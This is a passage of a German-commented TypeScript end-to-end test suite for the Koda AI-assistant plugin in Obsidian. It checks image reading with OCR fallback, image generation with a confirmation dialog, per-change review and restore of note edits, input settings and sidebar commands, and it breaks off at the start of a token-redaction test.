        detail55 = `read_image in der Werkzeugliste: ${angeboten} · Tool-Ergebnis als Parts [${parts.map((x) => x.type).join(", ")}] · URL ${url === `data:image/png;base64,${PNG_B64}` ? "= Datei" : `ABWEICHEND (${url.slice(0, 40)})`} · Verlauf traegt ${JSON.stringify(log.images)}, Base64 im Verlauf: ${log.base64}`;
      } catch (error) {
        detail55 = `Abbruch: ${errorMessage(error)}`;
      } finally {
        await fake55.close();
      }
      record("55. Vision: read_image bringt das Bild als image_url-Part im Tool-Ergebnis, der Verlauf traegt nur den Pfad", ok55, detail55);

      // ── 56: OCR-Kette — ein Modell ohne Vision bekommt den erkannten Text ──
      if (ocrVorher) {
        record("56. OCR: read_image liefert dem Text-Modell den erkannten Text, ohne Anbieter fehlt das Werkzeug", true, "uebersprungen — ein image-to-markdown-Eintrag existiert bereits (echtes Plugin oder Rest eines abgebrochenen Laufs)");
      } else {
        let ok56 = false; let detail56 = "nicht gelaufen";
        const fake56 = await startScriptedEndpoint((_b, n) => n === 1
          ? { toolCall: { name: "read_image", args: JSON.stringify({ path: BILD }) } }
          : { content: "Die Rechnung hat die Nummer 42." });
        try {
          await installOcrStub("Smoke-Rechnung 42");
          await setzeModell("qwen/qwen3.8-27b", fake56.url);
          await frageUndWarte("Lies " + BILD, fake56, 2);
          const b2 = fake56.bodies[1];
          const tn = b2 === undefined ? undefined : toolNachricht(b2);
          const text = typeof tn?.content === "string" ? tn.content : "";
          const angeboten = fake56.bodies[0]?.tools?.some((t) => t.function.name === "read_image") === true;
          const gesehen = await cdp.evaluate<string[]>(`return window.__kodaOcrSeen;`);
          // Gegenstueck: Anbieter weg → das Werkzeug verschwindet aus der Liste, ein Aufruf meldet Klartext.
          await removeOcrStub();
          const ohne = await cdp.evaluate<{ names: boolean; run: string }>(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            const r = await p.buildTools().run("read_image", { path: ${JSON.stringify(BILD)} });
            return { names: p.currentToolNames().includes("read_image"), run: r.ok ? "ok" : r.error };
          `);
          ok56 = angeboten && text.includes("Smoke-Rechnung 42") && !JSON.stringify(b2).includes("image_url")
            && gesehen.length === 1 && gesehen[0] === BILD && ohne.names === false && ohne.run !== "ok";
          detail56 = `Werkzeug angeboten: ${angeboten} · Tool-Ergebnis „${text.slice(0, 70).replace(/\s+/g, " ")}“ · image_url im Request: ${JSON.stringify(b2).includes("image_url")} · Anbieter gerufen mit ${JSON.stringify(gesehen)} · ohne Anbieter in der Liste: ${ohne.names}, Aufruf „${ohne.run.slice(0, 60)}“`;
        } catch (error) {
          detail56 = `Abbruch: ${errorMessage(error)}`;
        } finally {
          await fake56.close();
          await removeOcrStub();
        }
        record("56. OCR: read_image liefert dem Text-Modell den erkannten Text, ohne Anbieter fehlt das Werkzeug", ok56, detail56);
      }

      // ── 57: Bilderzeugung — frei im Koda-Ordner, sonst erst fragen (vor der Erzeugung) ──
      if (genVorher) {
        record("57. generate_image: im Koda-Ordner frei, sonst Rueckfrage VOR der Erzeugung, Ablehnung erzeugt nichts", true, "uebersprungen — ein local-image-generator-Eintrag existiert bereits");
      } else {
        let ok57 = false; let detail57 = "nicht gelaufen";
        try {
          await cdp.evaluate(`
            window.__kodaGenSeen = [];
            app.plugins.plugins["local-image-generator"] = { __kodaSmokeStub: true, api: { version: 1, generateImage: async (prompt, o) => { window.__kodaGenSeen.push({ prompt, folder: o.targetFolder }); return o.targetFolder + "/smoke57.png"; } } };
            return true;
          `);
          const angeboten = await cdp.evaluate<boolean>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].currentToolNames().includes("generate_image");`);
          const frei = await cdp.evaluate<{ r: { ok: boolean; content?: string }; modal: boolean }>(`
            const r = await app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].buildTools().run("generate_image", { prompt: "Smoke Hund" });
            return { r, modal: !!document.querySelector(".modal-container") };
          `);
          // Ausserhalb: das Modal erscheint, BEVOR der Anbieter gerufen wurde.
          const starte = (folder: string): Promise<unknown> => cdp.evaluate(`
            window.__kodaGen57 = null;
            app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].buildTools().run("generate_image", { prompt: "Smoke Logo", folder: ${JSON.stringify(folder)} }).then((r) => { window.__kodaGen57 = r; });
            return true;
          `);
          await starte("Projekte57");
          const modal = await pollUntil<string>(cdp, `const m = document.querySelector(".modal-container"); return m ? m.textContent : null;`, 8000);
          const vorClick = await cdp.evaluate<number>(`return window.__kodaGenSeen.length;`);
          await clickReal(cdp, `document.querySelector(".modal-container .modal-button-container button:last-child") ?? null`);
          const erlaubt = await pollUntil<{ ok: boolean; content?: string }>(cdp, `return window.__kodaGen57;`, 8000);
          await starte("Projekte57b");
          await pollUntil<boolean>(cdp, `return document.querySelector(".modal-container") ? true : null;`, 8000);
          await clickReal(cdp, `document.querySelector(".modal-container .modal-button-container button:first-child") ?? null`);
          const abgelehnt = await pollUntil<{ ok: boolean; error?: string }>(cdp, `return window.__kodaGen57;`, 8000);
          const seen = await cdp.evaluate<{ prompt: string; folder: string }[]>(`return window.__kodaGenSeen;`);
          ok57 = angeboten && frei.r.ok === true && (frei.r.content ?? "").includes("![[Koda/images/smoke57.png]]") && frei.modal === false
            && modal !== null && modal.includes("Smoke Logo") && modal.includes("Projekte57") && vorClick === 1
            && erlaubt?.ok === true && abgelehnt?.ok === false && abgelehnt.error === "vom Nutzer abgelehnt"
            && seen.length === 2 && seen[0]!.folder === "Koda/images" && seen[1]!.folder === "Projekte57";
          detail57 = `angeboten: ${angeboten} · Koda-Ordner: ${frei.r.ok ? `Embed ${(frei.r.content ?? "").includes("![[Koda/images/smoke57.png]]")}` : "FEHLER"}, Modal ${frei.modal} · ausserhalb: Modal mit Prompt+Ordner ${modal !== null && modal.includes("Smoke Logo") && modal.includes("Projekte57")}, Anbieter vor dem Klick gerufen: ${vorClick} Mal · nach Zustimmung ok ${erlaubt?.ok} · Ablehnung „${abgelehnt?.error}“ · Anbieter insgesamt ${JSON.stringify(seen.map((x) => x.folder))}`;
        } catch (error) {
          detail57 = `Abbruch: ${errorMessage(error)}`;
        } finally {
          await cdp.evaluate(`
            if (app.plugins.plugins["local-image-generator"]?.__kodaSmokeStub) delete app.plugins.plugins["local-image-generator"];
            delete window.__kodaGenSeen; delete window.__kodaGen57;
            return true;
          `).catch(() => undefined);
          await schliesseDialog(cdp).catch(() => undefined);
        }
        record("57. generate_image: im Koda-Ordner frei, sonst Rueckfrage VOR der Erzeugung, Ablehnung erzeugt nichts", ok57, detail57);
      }

      // ── 58: Vision-Fehler → Rueckfall auf Texterkennung ──
      if (ocrVorher) {
        record("58. Vision-Fehler: HTTP 400 nach einem Bild faellt auf Texterkennung zurueck, die Runde wiederholt sich", true, "uebersprungen — ein image-to-markdown-Eintrag existiert bereits");
      } else {
        let ok58 = false; let detail58 = "nicht gelaufen";
        const fake58 = await startScriptedEndpoint((b, n) => n === 1
          ? { toolCall: { name: "read_image", args: JSON.stringify({ path: BILD }) } }
          : JSON.stringify(b).includes("image_url")
            ? { status: 400, errorMessage: "image input is not supported" }
            : { content: "Laut Text: Rechnung 42." });
        try {
          await installOcrStub("Smoke-Rechnung 42");
          await setzeModell("google/gemma-4-e4b", fake58.url);
          await frageUndWarte("Lies " + BILD, fake58, 3);
          const [b2, b3] = [fake58.bodies[1], fake58.bodies[2]];
          const t3 = b3 === undefined ? undefined : toolNachricht(b3);
          const text3 = typeof t3?.content === "string" ? t3.content : "";
          const log = await cdp.evaluate<{ images: unknown; text: string; letzte: string }>(`
            const log = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].chatLog;
            const t = log.find((m) => m.role === "tool");
            return { images: t?.images ?? null, text: t?.content ?? "", letzte: log[log.length - 1]?.content ?? "" };
          `);
          ok58 = fake58.bodies.length === 3 && b2 !== undefined && JSON.stringify(b2).includes("image_url")
            && !JSON.stringify(b3).includes("image_url") && text3.includes("Smoke-Rechnung 42")
            && log.images === null && log.text.includes("Smoke-Rechnung 42") && log.letzte.includes("Rechnung 42");
          detail58 = `Anfragen ${fake58.bodies.length} · 2. mit image_url: ${b2 !== undefined && JSON.stringify(b2).includes("image_url")} (→ HTTP 400) · 3. ohne Bild, Text „${text3.slice(0, 60).replace(/\s+/g, " ")}“ · Verlauf geheilt: images ${JSON.stringify(log.images)} · Antwort „${log.letzte.slice(0, 40)}“`;
        } catch (error) {
          detail58 = `Abbruch: ${errorMessage(error)}`;
        } finally {
          await fake58.close();
          await removeOcrStub();
        }
        record("58. Vision-Fehler: HTTP 400 nach einem Bild faellt auf Texterkennung zurueck, die Runde wiederholt sich", ok58, detail58);
      }

      // ── 142: Beschreibung vor Texterkennung (Welle 37) — dasselbe api-Objekt traegt extractText UND describeImage ──
      {
        const P142 = PUNKTE.find((n) => n.startsWith("142. "))!;
        if (ocrVorher) {
          skipped(P142, "ein image-to-markdown-Eintrag existiert bereits (echtes Plugin oder Rest eines abgebrochenen Laufs): der Stub kaeme nicht an");
        } else {
          const installDescribeStub = (modus: "ok" | "busy"): Promise<unknown> => cdp.evaluate(`
            window.__kodaOcrSeen = []; window.__kodaDescSeen = [];
            app.plugins.plugins["image-to-markdown"] = { __kodaSmokeStub: true, api: { version: 1,
              extractText: async (p) => { window.__kodaOcrSeen.push(p); return "Smoke-Rechnung 42"; },
              describeImage: async (p, o) => { window.__kodaDescSeen.push({ p, language: o?.language }); return ${modus === "ok" ? `{ text: "Smoke-Beschreibung: ein Beleg mit Betrag", model: "smoke-vl" }` : `{ error: "busy", message: "smoke-busy" }`}; } } };
            return true;
          `);
          const lauf = async (modus: "ok" | "busy"): Promise<{ text: string; bild: boolean; ocr: string[]; desc: Array<{ p: string; language?: string }> } | null> => {
            const fake = await startScriptedEndpoint((_b, n) => n === 1
              ? { toolCall: { name: "read_image", args: JSON.stringify({ path: BILD }) } }
              : { content: "Antwort." });
            try {
              await installDescribeStub(modus);
              await setzeModell("qwen/qwen3.8-27b", fake.url);
              await frageUndWarte("Lies " + BILD, fake, 2);
              const b2 = fake.bodies[1];
              if (b2 === undefined) return null;
              const tn = toolNachricht(b2);
              const gesehen = await cdp.evaluate<{ ocr: string[]; desc: Array<{ p: string; language?: string }> }>(`return { ocr: window.__kodaOcrSeen, desc: window.__kodaDescSeen };`);
              return { text: typeof tn?.content === "string" ? tn.content : "", bild: JSON.stringify(b2).includes("image_url"), ...gesehen };
            } finally {
              await fake.close();
              await cdp.evaluate(`delete window.__kodaDescSeen; return true;`).catch(() => undefined);
              await removeOcrStub();
            }
          };
          try {
            const a = await lauf("ok");
            const g = await lauf("busy");
            if (a === null || g === null) unmeasured(P142, "die zweite Anfrage kam nicht an");
            else {
              const okA = a.text.includes("Smoke-Beschreibung") && a.text.includes("smoke-vl") && a.text.includes("Bildbeschreibung") && !a.text.includes("Smoke-Rechnung 42")
                && !a.bild && a.desc.length === 1 && a.desc[0]?.p === BILD && a.desc[0]?.language === "de" && a.ocr.length === 0;
              const okG = g.text.includes("Smoke-Rechnung 42") && !g.text.includes("Smoke-Beschreibung") && g.desc.length === 1 && g.ocr.length === 1 && g.ocr[0] === BILD;
              record(P142, okA && okG, `Beschreibung: Tool-Ergebnis „${a.text.slice(0, 80).replace(/\s+/g, " ")}“ · describeImage ${JSON.stringify(a.desc)} · extractText ${JSON.stringify(a.ocr)} · image_url ${a.bild} || Gegenprobe (busy): Tool-Ergebnis „${g.text.slice(0, 60).replace(/\s+/g, " ")}“ · describeImage ${g.desc.length}x · extractText ${JSON.stringify(g.ocr)}`);
            }
          } catch (error) { unmeasured(P142, `Abbruch: ${errorMessage(error)}`); }
        }
      }
    } finally {
      await raeumeBildAuf();
      await removeOcrStub();
    }

    // --- 143. „Ordner zum Kontext hinzufuegen“ ueber den Befehl und den Ordner-Dialog des Kits (`pickFolder`) -------------------------
    // Die Unit-Tests sehen den Dialog nicht: dass er sich oeffnet, die Ordner anbietet und die Wahl (Obsidian ruft `onClose` VOR
    // `onChooseItem`) ankommt, zeigt nur das Fenster. Abbruch zuerst, als Gegenstueck: ohne Wahl darf nichts eingetragen werden.
    // Gegenprobe: in `addContextFolder` (src/vendor/kit-app/koda-agent/obsidian/app.ts) `this.addContextPaths(pfade)` streichen → der Punkt wird rot.
    {
      const P143 = PUNKTE.find((n) => n.startsWith("143. "))!;
      const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
      const oeffne = (): Promise<unknown> => cdp.evaluate(`app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":context-add-folder")}); return true;`);
      const dialog = (): Promise<{ hinweis: string; eintraege: string[] } | null> => pollUntil<{ hinweis: string; eintraege: string[] }>(cdp, `
        const i = document.querySelector(".prompt input.prompt-input");
        const e = [...document.querySelectorAll(".prompt .suggestion-item")].map((x) => x.textContent.trim());
        return i && e.length > 0 ? { hinweis: i.placeholder, eintraege: e } : null;`, 8_000).catch(() => null);
      // Ein Fuzzy-Dialog ist `.prompt`, nicht `.modal` (`schliesseDialog` sieht ihn nicht): Escape ans Eingabefeld, dann warten, bis er weg ist.
      const brichAb = async (): Promise<boolean> => {
        await cdp.evaluate(`document.querySelector(".prompt input.prompt-input")?.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", code: "Escape", bubbles: true })); return true;`);
        return await pollUntil<boolean>(cdp, `return document.querySelector(".prompt") === null ? true : null;`, 5_000).catch(() => null) === true;
      };
      try {
        await cdp.evaluate(`${PL}.resetContextSelection(); return true;`);
        await oeffne();
        const erster = await dialog();
        if (erster === null) throw new Error("kein Ordner-Dialog nach dem Befehl");
        if (!await brichAb()) throw new Error("der Ordner-Dialog blieb nach Escape offen");
        await new Promise((r) => setTimeout(r, 500));
        const nachAbbruch = await cdp.evaluate<string[]>(`return [...${PL}.contextManual];`);
        await oeffne();
        if (await dialog() === null) throw new Error("kein Ordner-Dialog beim zweiten Aufruf");
        await cdp.evaluate(`const i = document.querySelector(".prompt input.prompt-input"); i.value = "Notes"; i.dispatchEvent(new Event("input")); return true;`);
        const zeile = `([...document.querySelectorAll(".prompt .suggestion-item")].find((x) => x.textContent.trim() === "Notes") ?? null)`;
        if (await pollUntil<boolean>(cdp, `return ${zeile} !== null ? true : null;`, 8_000).catch(() => null) !== true) throw new Error("Eintrag „Notes“ nicht im Dialog");
        if (!await clickReal(cdp, zeile)) throw new Error("Eintrag „Notes“ nicht klickbar");
        const eingetragen = await pollUntil<string[]>(cdp, `const m = [...${PL}.contextManual]; return m.length > 0 ? m : null;`, 8_000).catch(() => null);
        const soll = await cdp.evaluate<string[]>(`return app.vault.getMarkdownFiles().map((f) => f.path).filter((x) => x.startsWith("Notes/")).sort();`);
        const ist = [...(eingetragen ?? [])].sort();
        const ok = nachAbbruch.length === 0 && soll.length > 0 && JSON.stringify(ist) === JSON.stringify(soll);
        record(P143, ok, `Platzhalter „${erster.hinweis}“ · ${erster.eintraege.length} Ordner angeboten · nach Abbruch ${nachAbbruch.length} Eintraege · nach Wahl [${ist.join(", ")}] · Soll [${soll.join(", ")}]`);
      } catch (error) {
        record(P143, false, `Abbruch: ${errorMessage(error)}`);
      } finally {
        await brichAb().catch(() => undefined);
        await cdp.evaluate(`${PL}.resetContextSelection(); return true;`).catch(() => undefined);
      }
    }

    // --- 144–148. Pruefen je Aenderung, gesicherte Laeufe, „In der Notiz“, Eingabe, Notiz-Befehle bei fokussierter Seitenleiste (Welle 42, Runde A und B) --------
    // Die Unit-Tests fahren Freigabe und Laeufe gegen Attrappen; ob die Dialoge des Kits im echten Fenster bedienbar sind, die Marken im Live Preview richtig aussehen und die Befehle
    // bei fokussierter Seitenleiste greifen, zeigt nur Obsidian. Kein Modell: die Werkzeuge laufen ueber `buildTools().run`.
    {
      const P144 = PUNKTE.find((x) => x.startsWith("144. "))!;
      const P145 = PUNKTE.find((x) => x.startsWith("145. "))!;
      const P146 = PUNKTE.find((x) => x.startsWith("146. "))!;
      const P147 = PUNKTE.find((x) => x.startsWith("147. "))!;
      const P148 = PUNKTE.find((x) => x.startsWith("148. "))!;
      const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
      const NOTIZ = "Notes/Smoke144.md";
      const ALT = "eins alt\n\nMitte bleibt.\n\nzwei alt\n";
      const NEU = "eins neu\n\nMitte bleibt.\n\nzwei neu\n";
      const bilderDir = bilderOrdner;
      const bild = async (name: string, selektor?: string): Promise<void> => {
        if (bilderDir === "") return;
        mkdirSync(bilderDir, { recursive: true });
        for (const dunkel of [false, true]) {
          await cdp.evaluate(`app.vault.setConfig("theme", ${dunkel ? '"obsidian"' : '"moonstone"'}); app.workspace.trigger("css-change"); return true;`);
          await new Promise((r) => setTimeout(r, 500));
          const box = selektor === undefined ? undefined : (await boxOf(cdp, selektor)) ?? undefined;
          writeFileSync(`${bilderDir}/${name}-${dunkel ? "dunkel" : "hell"}.png`, await capture(cdp, box));
        }
        await cdp.evaluate(`app.vault.setConfig("theme", "moonstone"); app.workspace.trigger("css-change"); return true;`);
      };
      const themaVorher = await cdp.evaluate<unknown>(`return app.vault.getConfig("theme") ?? "moonstone";`);
      const lies = (): Promise<string | null> => cdp.evaluate<string | null>(`const f = app.vault.getFileByPath(${JSON.stringify(NOTIZ)}); return f ? await app.vault.read(f) : null;`);
      const neuAnlegen = (): Promise<unknown> => cdp.evaluate(`
        app.workspace.getLeavesOfType("markdown").filter((l) => l.view.file?.path === ${JSON.stringify(NOTIZ)}).forEach((l) => l.detach());
        const alt = app.vault.getFileByPath(${JSON.stringify(NOTIZ)}); if (alt) await app.vault.delete(alt);
        await app.vault.create(${JSON.stringify(NOTIZ)}, ${JSON.stringify(ALT)}); return true;`);
      const werkzeug = (name: string, args: unknown): Promise<unknown> => cdp.evaluate(`window.__koda144 = null; ${PL}.buildTools().run(${JSON.stringify(name)}, ${JSON.stringify(args)}).then((r) => { window.__koda144 = r; }); return true;`);
      const ergebnis = (): Promise<{ ok: boolean; content?: string; error?: string } | null> => pollUntil<{ ok: boolean; content?: string; error?: string }>(cdp, `return window.__koda144;`, 10_000).catch(() => null);
      const klick = async (selektor: string): Promise<void> => {
        const da = await pollUntil<boolean>(cdp, `return document.querySelector(${JSON.stringify(selektor)}) ? true : null;`, 8_000).catch(() => null);
        if (da !== true) throw new Error(`nicht im DOM: ${selektor}`);
        await cdp.evaluate(`document.querySelector(${JSON.stringify(selektor)}).click(); return true;`);
        await new Promise((r) => setTimeout(r, 400));
      };
      /** „Gesicherte Laeufe“ ueber den Befehl, den juengsten Lauf waehlen, den Rueckhol-Dialog bestaetigen. */
      const holeZurueck = async (): Promise<string> => {
        await cdp.evaluate(`app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":restore-run")}); return true;`);
        const zeile = await pollUntil<string>(cdp, `const r = document.querySelector(".okit-snap-modal .okit-vlist-row"); return r ? r.textContent : null;`, 8_000);
        await klick(".okit-snap-modal .okit-vlist-row");
        await pollUntil<boolean>(cdp, `return document.querySelectorAll(".modal-container .modal").length > 1 ? true : null;`, 8_000);
        await cdp.evaluate(`const m = [...document.querySelectorAll(".modal-container .modal")].pop(); m.querySelector(".modal-button-container button.mod-cta").click(); return true;`);
        await new Promise((r) => setTimeout(r, 900));
        await schliesseDialog(cdp).catch(() => undefined);
        return zeile ?? "";
      };

      // 144: je Aenderung pruefen, Teil annehmen, Rueckholen
      try {
        await neuAnlegen();
        await werkzeug("write_note", { path: NOTIZ, content: NEU, mode: "replace" });
        const karten = await pollUntil<number>(cdp, `const n = document.querySelectorAll(".okit-change-review-modal .okit-review-card").length; return n > 0 ? n : null;`, 8_000);
        await bild("pruefen-dialog", ".okit-change-review-modal");
        await cdp.evaluate(`document.querySelectorAll(".okit-change-review-modal .okit-review-card")[1].querySelector(".okit-review-reject").click(); return true;`);
        await new Promise((r) => setTimeout(r, 400));
        await bild("pruefen-dialog-abgelehnt", ".okit-change-review-modal");
        await klick(".okit-change-review-modal .modal-button-container button.mod-cta");
        const r = await ergebnis();
        const geschrieben = await lies();
        const zeile = await holeZurueck();
        const zurueck = await lies();
        const ok = karten === 2 && r?.ok === true && geschrieben === "eins neu\n\nMitte bleibt.\n\nzwei alt\n" && zurueck === ALT;
        record(P144, ok, `${karten} Karten · Ergebnis ok ${r?.ok} · geschrieben ${JSON.stringify(geschrieben)} · Lauf „${zeile.slice(0, 80)}“ · zurueckgeholt ${zurueck === ALT}`);
      } catch (error) { record(P144, false, `Abbruch: ${errorMessage(error)}`); }
      finally { await schliesseDialog(cdp).catch(() => undefined); await schliesseDialog(cdp).catch(() => undefined); }

      // 145: In der Notiz — Marken, kein Dialog, im Live Preview nur der alte Text durchgestrichen
      const pruefVorher = await cdp.evaluate<string>(`return ${PL}.settings.changeReview;`);
      try {
        await neuAnlegen();
        await cdp.evaluate(`${PL}.settings.changeReview = "in-note";
          const leaf = app.workspace.getMostRecentLeaf(app.workspace.rootSplit) ?? app.workspace.getLeaf(true);
          await leaf.openFile(app.vault.getFileByPath(${JSON.stringify(NOTIZ)}), { active: true });
          await leaf.setViewState({ type: "markdown", state: { file: ${JSON.stringify(NOTIZ)}, mode: "source", source: false }, active: true }); return true;`);
        await new Promise((r) => setTimeout(r, 900));
        await werkzeug("write_note", { path: NOTIZ, content: NEU, mode: "replace" });
        const r = await ergebnis();
        await new Promise((r) => setTimeout(r, 900));
        const m = await cdp.evaluate<{ dialog: boolean; text: string; neu: boolean[]; alt: boolean[] }>(`
          const v = app.workspace.getLeavesOfType("markdown").map((l) => l.view).find((v) => v.file?.path === ${JSON.stringify(NOTIZ)});
          v.editor.setCursor({ line: 2, ch: 0 }); await new Promise((r) => setTimeout(r, 400));
          const root = v.contentEl.querySelector(".cm-content");
          const strich = (el) => { for (let n = el; n && !n.classList.contains("cm-line"); n = n.parentElement) if (getComputedStyle(n).textDecorationLine.includes("line-through")) return true; return false; };
          return { dialog: !!document.querySelector(".okit-change-review-modal"), text: v.editor.getValue(),
            neu: [...root.querySelectorAll(".okit-critic-ins")].map(strich), alt: [...root.querySelectorAll(".okit-critic-del")].map(strich) };`);
        await bild("in-der-notiz");
        const ok = r?.ok === true && !m.dialog && m.text.includes("{~~") && m.neu.length > 0 && !m.neu.includes(true) && m.alt.length > 0 && !m.alt.includes(false);
        record(P145, ok, `Ergebnis ok ${r?.ok} · Dialog ${m.dialog} · Notiz ${JSON.stringify(m.text)} · neu durchgestrichen ${m.neu.filter(Boolean).length}/${m.neu.length} · alt ${m.alt.filter(Boolean).length}/${m.alt.length}`);
      } catch (error) { record(P145, false, `Abbruch: ${errorMessage(error)}`); }
      finally { await cdp.evaluate(`${PL}.settings.changeReview = ${JSON.stringify(pruefVorher)}; return true;`).catch(() => undefined); await schliesseDialog(cdp).catch(() => undefined); }

      // 146: Loeschen sichert den Stand, „Gesicherte Laeufe“ legt die Notiz wieder an
      try {
        await neuAnlegen();
        await werkzeug("delete_note", { path: NOTIZ });
        await pollUntil<boolean>(cdp, `return document.querySelector(".modal-container .modal-button-container button") ? true : null;`, 8_000);
        await cdp.evaluate(`const m = [...document.querySelectorAll(".modal-container .modal")].pop(); const k = [...m.querySelectorAll(".modal-button-container button")]; (k.find((b) => b.classList.contains("mod-destructive") || b.classList.contains("mod-warning")) ?? k.find((b) => b.classList.contains("mod-cta"))).click(); return true;`);
        const r = await ergebnis();
        const weg = await lies();
        const zeile = await holeZurueck();
        const zurueck = await lies();
        record(P146, r?.ok === true && weg === null && zurueck === ALT, `Ergebnis ok ${r?.ok} · nach Loeschen ${weg === null ? "weg" : "noch da"} · Lauf „${zeile.slice(0, 80)}“ · wieder angelegt ${zurueck === ALT}`);
      } catch (error) { record(P146, false, `Abbruch: ${errorMessage(error)}`); }
      finally { await schliesseDialog(cdp).catch(() => undefined); await schliesseDialog(cdp).catch(() => undefined); }

      // 147: Eingabe — „Enter sendet“ aus und Eingabe oben
      const eingabeVorher = await cdp.evaluate<{ enter: boolean; pos: string }>(`return { enter: ${PL}.settings.enterSends, pos: ${PL}.settings.chatInputPosition };`);
      const neueAnsicht = (): Promise<unknown> => cdp.evaluate(`app.workspace.detachLeavesOfType(${JSON.stringify(VIEW_TYPE)}); await new Promise((r) => setTimeout(r, 300)); await ${PL}.activateView(); await new Promise((r) => setTimeout(r, 900)); return true;`);
      try {
        await cdp.evaluate(`${PL}.settings.enterSends = false; ${PL}.settings.chatInputPosition = "top"; return true;`);
        await neueAnsicht();
        await cdp.evaluate(`window.__koda147 = []; ${attrappe("ask", "(q) => { window.__koda147.push(q); return Promise.resolve(); }")} return true;`);
        const m = await cdp.evaluate<{ nachEnter: number; nachShift: string[]; oben: boolean }>(`
          const i = document.querySelector(".koda-input");
          const taste = (shiftKey) => i.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", shiftKey, bubbles: true, cancelable: true }));
          i.value = "smoke 147"; taste(false); const nachEnter = window.__koda147.length;
          taste(true); await new Promise((r) => setTimeout(r, 200));
          const bar = document.querySelector(".koda-input-bar").getBoundingClientRect(); const log = document.querySelector(".koda-log").getBoundingClientRect();
          return { nachEnter, nachShift: [...window.__koda147], oben: bar.bottom <= log.top + 1 };`);
        await bild("eingabe-oben");
        record(P147, m.nachEnter === 0 && m.nachShift.length === 1 && m.nachShift[0] === "smoke 147" && m.oben, `nach Enter ${m.nachEnter} gesendet · nach Shift+Enter ${JSON.stringify(m.nachShift)} · Eingabe ueber dem Verlauf ${m.oben}`);
      } catch (error) { record(P147, false, `Abbruch: ${errorMessage(error)}`); }
      finally {
        await cdp.evaluate(`${raeumeAttrappe("ask")} ${PL}.settings.enterSends = ${JSON.stringify(eingabeVorher.enter)}; ${PL}.settings.chatInputPosition = ${JSON.stringify(eingabeVorher.pos)}; return true;`).catch(() => undefined);
        await neueAnsicht().catch(() => undefined);
      }

      // 148: Notiz-Befehle bei fokussierter eigener Seitenleiste (die aktive Ansicht ist Koda)
      try {
        await neuAnlegen();
        await cdp.evaluate(`const leaf = app.workspace.getMostRecentLeaf(app.workspace.rootSplit) ?? app.workspace.getLeaf(true); await leaf.openFile(app.vault.getFileByPath(${JSON.stringify(NOTIZ)}), { active: true });
          await ${PL}.activateView(); const k = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0]; app.workspace.setActiveLeaf(k, { focus: true }); document.querySelector(".koda-input").focus(); ${PL}.resetContextSelection(); return true;`);
        await new Promise((r) => setTimeout(r, 500));
        const m = await cdp.evaluate<{ aktiv: string; staende: boolean; laeufe: boolean }>(`
          const c = (id) => app.commands.commands[${JSON.stringify(PLUGIN_ID)} + ":" + id];
          return { aktiv: app.workspace.activeLeaf?.view.getViewType() ?? "", staende: c("file-versions")?.checkCallback(true) === true, laeufe: !!c("restore-run") };`);
        await cdp.evaluate(`app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":file-versions")}); return true;`);
        const pfad = await pollUntil<string>(cdp, `return document.querySelector(".okit-snap-modal .okit-snap-path")?.textContent ?? null;`, 8_000).catch(() => null);
        await bild("staende-dieser-datei", ".okit-snap-modal");
        await schliesseDialog(cdp);
        await cdp.evaluate(`app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":context-add-active")}); return true;`);
        await new Promise((r) => setTimeout(r, 400));
        const kontext = await cdp.evaluate<string[]>(`return [...${PL}.contextManual];`);
        record(P148, m.aktiv === VIEW_TYPE && m.staende && m.laeufe && pfad === NOTIZ && kontext.includes(NOTIZ), `aktive Ansicht ${m.aktiv} · „Staende dieser Datei“ verfuegbar ${m.staende}, oeffnet ${pfad} · „Gesicherte Laeufe“ ${m.laeufe} · „Aktive Notiz“ traegt ein ${JSON.stringify(kontext)}`);
      } catch (error) { record(P148, false, `Abbruch: ${errorMessage(error)}`); }
      finally {
        await schliesseDialog(cdp).catch(() => undefined);
        await cdp.evaluate(`${PL}.resetContextSelection(); app.workspace.getLeavesOfType("markdown").filter((l) => l.view.file?.path === ${JSON.stringify(NOTIZ)}).forEach((l) => l.detach()); const f = app.vault.getFileByPath(${JSON.stringify(NOTIZ)}); if (f) await app.vault.delete(f); app.vault.setConfig("theme", ${JSON.stringify(themaVorher)}); app.workspace.trigger("css-change"); return true;`).catch(() => undefined);
      }
    }

    // --- 59–62. Verbindungs-Bausteine des Kits (Welle 15, obsidian-kit 0.51.2) ----------------
    // Koda behaelt `createChatClient` und tauscht nur Einzelbausteine: Schwaerzung (Chat-Client),
    // Schluesselbund (Endpunkt-Liste/-Aufloesung) und Neutralisierung (Antwort-Rendering). Die
    // Naht zum Host, die kein Unit-Test sieht: was WIRKLICH auf den Draht geht und was im DOM steht.
    const TOKEN_KERN = "abc123def456ghi789";
    const TOKEN = `Bearer ${TOKEN_KERN}`;
    const modusVorher59 = await cdp.evaluate<string>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].contextMode;`);
    const labDa59 = await cdp.evaluate<boolean>(`return !!app.plugins.plugins["llm-lab"];`);
    try {
      // ── 59: Schwaerzung ueber edit_active_note — das Original kommt in die Notiz, der Draht sieht Platzhalter ──
      let ok59 = false; let detail59 = "nicht gelaufen";
      let ok62 = false; let detail62 = "nicht gelaufen";
      const fake59 = await startScriptedEndpoint((b, n) => {
        if (n !== 1) return { content: "Erledigt." };
        const ph = /\[redacted-token-\d+\]/.exec(JSON.stringify(b))?.[0] ?? "KEIN-PLATZHALTER";
        return { toolCall: { name: "edit_active_note", args: JSON.stringify({ path: "Notes/Project plan.md", mode: "replace_selection", text: `Auth: ${ph}` }) } };
      });
      try {
        await setzeModell("smoke-model", fake59.url);
        if (!labDa59) {
          await cdp.evaluate(`
            window.__kodaLab59 = [];
